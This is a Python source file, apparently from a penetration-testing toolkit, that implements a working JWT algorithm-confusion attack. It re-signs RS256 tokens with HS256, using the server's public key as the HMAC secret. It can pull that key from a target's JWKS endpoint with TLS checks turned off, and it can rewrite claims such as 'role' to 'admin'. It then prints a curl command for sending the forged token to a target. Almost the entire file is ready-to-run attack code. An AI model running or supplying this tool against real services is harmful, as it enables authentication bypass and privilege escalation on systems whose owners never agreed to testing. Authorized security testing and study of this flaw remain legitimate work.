#!/usr/bin/env python3
"""
JWT Algorithm Confusion (RS256 -> HS256) Attack Tool

Description:
    Exploits JWT algorithm confusion by re-signing an RS256 token using
    HS256 with the server's RSA public key as the HMAC secret. If the
    server uses the same key variable for both RSA verification and HMAC
    verification, the forged token will be accepted.

Usage:
    python jwt-key-confusion.py -t "eyJ..." -k public_key.pem
    python jwt-key-confusion.py -t "eyJ..." -k public_key.pem --modify '{"role":"admin"}'
    python jwt-key-confusion.py -t "eyJ..." --jwks-url https://target.com/.well-known/jwks.json

Related KB Article:
    webapp-kb/10-api-security/jwt-attacks.md
"""

import argparse
import base64
import hashlib
import hmac
import json
import struct
import sys
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def b64url_decode(data):
    """Decode base64url with padding correction."""
    padding = 4 - len(data) % 4
    if padding != 4:
        data += "=" * padding
    return base64.urlsafe_b64decode(data)


def b64url_encode(data):
    """Encode bytes to base64url without padding."""
    if isinstance(data, str):
        data = data.encode("utf-8")
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def decode_jwt(token):
    """Decode JWT into header, payload, and signature parts.

    Args:
        token: JWT string

    Returns:
        Tuple of (header_dict, payload_dict, parts_list)
    """
    parts = token.strip().split(".")
    if len(parts) != 3:
        print("[!] Invalid JWT format", file=sys.stderr)
        sys.exit(1)

    header = json.loads(b64url_decode(parts[0]))
    payload = json.loads(b64url_decode(parts[1]))
    return header, payload, parts


def load_public_key(key_path):
    """Load a PEM public key file as raw bytes.

    The key is used as-is (including PEM headers/footers and newlines)
    as the HMAC secret, since that is what vulnerable implementations use.

    Args:
        key_path: Path to PEM public key file

    Returns:
        Raw key bytes
    """
    try:
        with open(key_path, "rb") as f:
            return f.read()
    except IOError as e:
        print("[!] Cannot read key file: %s" % e, file=sys.stderr)
        sys.exit(1)


def fetch_jwks_key(jwks_url):
    """Fetch the RSA public key from a JWKS endpoint.

    Converts the JWK RSA key (n, e values) to PEM format bytes.

    Args:
        jwks_url: URL to JWKS endpoint

    Returns:
        PEM-formatted public key bytes
    """
    try:
        resp = requests.get(jwks_url, timeout=10, verify=False)
        jwks = resp.json()
    except (requests.RequestException, ValueError) as e:
        print("[!] Failed to fetch JWKS: %s" % e, file=sys.stderr)
        sys.exit(1)

    keys = jwks.get("keys", [])
    rsa_keys = [k for k in keys if k.get("kty") == "RSA"]
    if not rsa_keys:
        print("[!] No RSA keys found in JWKS", file=sys.stderr)
        sys.exit(1)

    key = rsa_keys[0]
    print("[*] Using JWKS key kid=%s" % key.get("kid", "N/A"), file=sys.stderr)

    # Convert JWK to PEM (simplified DER encoding)
    n_bytes = b64url_decode(key["n"])
    e_bytes = b64url_decode(key["e"])

    # Build a minimal DER-encoded RSAPublicKey
    pem = jwk_to_pem(n_bytes, e_bytes)
    return pem


def jwk_to_pem(n_bytes, e_bytes):
    """Convert RSA JWK components (n, e) to PEM format.

    Args:
        n_bytes: RSA modulus bytes
        e_bytes: RSA exponent bytes

    Returns:
        PEM-formatted bytes
    """
    def der_integer(value_bytes):
        # Ensure positive by prepending 0x00 if high bit set
        if value_bytes[0] & 0x80:
            value_bytes = b"\x00" + value_bytes
        return der_tag(0x02, value_bytes)

    def der_tag(tag, content):
        length = len(content)
        if length < 128:
            return bytes([tag, length]) + content
        elif length < 256:
            return bytes([tag, 0x81, length]) + content
        else:
            return bytes([tag, 0x82]) + struct.pack(">H", length) + content

    def der_sequence(content):
        return der_tag(0x30, content)

    def der_bitstring(content):
        return der_tag(0x03, b"\x00" + content)

    # RSA public key DER structure
    rsa_key = der_sequence(der_integer(n_bytes) + der_integer(e_bytes))

    # Algorithm identifier for RSA
    # OID 1.2.840.113549.1.1.1 (rsaEncryption) + NULL
    alg_id = der_sequence(
        b"\x06\x09\x2a\x86\x48\x86\xf7\x0d\x01\x01\x01\x05\x00"
    )

    # SubjectPublicKeyInfo
    spki = der_sequence(alg_id + der_bitstring(rsa_key))

    # Encode as PEM
    b64 = base64.b64encode(spki).decode("ascii")
    lines = [b64[i:i+64] for i in range(0, len(b64), 64)]
    pem = "-----BEGIN PUBLIC KEY-----\n"
    pem += "\n".join(lines)
    pem += "\n-----END PUBLIC KEY-----\n"
    return pem.encode("utf-8")


def forge_token(header, payload, key_bytes, algorithm="HS256"):
    """Create a forged JWT using HMAC with the provided key.

    Args:
        header: Header dict (will be modified to use HS256)
        payload: Payload dict
        key_bytes: Raw key bytes to use as HMAC secret
        algorithm: Target HMAC algorithm

    Returns:
        Forged JWT string
    """
    alg_map = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
    hash_func = alg_map.get(algorithm)
    if not hash_func:
        print("[!] Unsupported algorithm: %s" % algorithm, file=sys.stderr)
        sys.exit(1)

    # Modify header to use HMAC algorithm
    new_header = dict(header)
    new_header["alg"] = algorithm

    # Encode header and payload
    header_b64 = b64url_encode(json.dumps(new_header, separators=(",", ":")))
    payload_b64 = b64url_encode(json.dumps(payload, separators=(",", ":")))

    signing_input = ("%s.%s" % (header_b64, payload_b64)).encode("ascii")

    # Sign with HMAC using the public key as the secret
    signature = hmac.new(key_bytes, signing_input, hash_func).digest()
    signature_b64 = b64url_encode(signature)

    return "%s.%s.%s" % (header_b64, payload_b64, signature_b64)


def main():
    parser = argparse.ArgumentParser(
        description="JWT RS256->HS256 Algorithm Confusion Attack"
    )
    parser.add_argument("-t", "--token", required=True,
                        help="Original RS256 JWT token")
    parser.add_argument("-k", "--key", default=None,
                        help="Path to RSA public key PEM file")
    parser.add_argument("--jwks-url", default=None,
                        help="JWKS endpoint URL to fetch public key")
    parser.add_argument("--modify", default=None,
                        help='JSON payload modifications (e.g., \'{"role":"admin"}\')')
    parser.add_argument("--algorithm", default="HS256",
                        choices=["HS256", "HS384", "HS512"],
                        help="Target HMAC algorithm (default: HS256)")
    parser.add_argument("--strip-newline", action="store_true",
                        help="Strip trailing newline from PEM key bytes")

    args = parser.parse_args()

    if not args.key and not args.jwks_url:
        print("[!] Provide --key or --jwks-url", file=sys.stderr)
        sys.exit(1)

    # Decode original token
    header, payload, parts = decode_jwt(args.token)
    print("[*] Original algorithm: %s" % header.get("alg", "unknown"))
    print("[*] Original payload:   %s" % json.dumps(payload))

    # Load public key
    if args.jwks_url:
        key_bytes = fetch_jwks_key(args.jwks_url)
    else:
        key_bytes = load_public_key(args.key)

    if args.strip_newline:
        key_bytes = key_bytes.rstrip(b"\n").rstrip(b"\r")

    print("[*] Key size: %d bytes" % len(key_bytes))

    # Apply payload modifications
    if args.modify:
        try:
            mods = json.loads(args.modify)
            payload.update(mods)
            print("[*] Modified payload:   %s" % json.dumps(payload))
        except json.JSONDecodeError as e:
            print("[!] Invalid JSON in --modify: %s" % e, file=sys.stderr)
            sys.exit(1)

    # Forge the token
    forged = forge_token(header, payload, key_bytes, args.algorithm)

    print("\n[+] Forged token (%s with public key as HMAC secret):" % args.algorithm)
    print(forged)
    print("\n[*] Test with:")
    print('  curl -H "Authorization: Bearer %s" <TARGET_URL>' % forged)


if __name__ == "__main__":
    main()
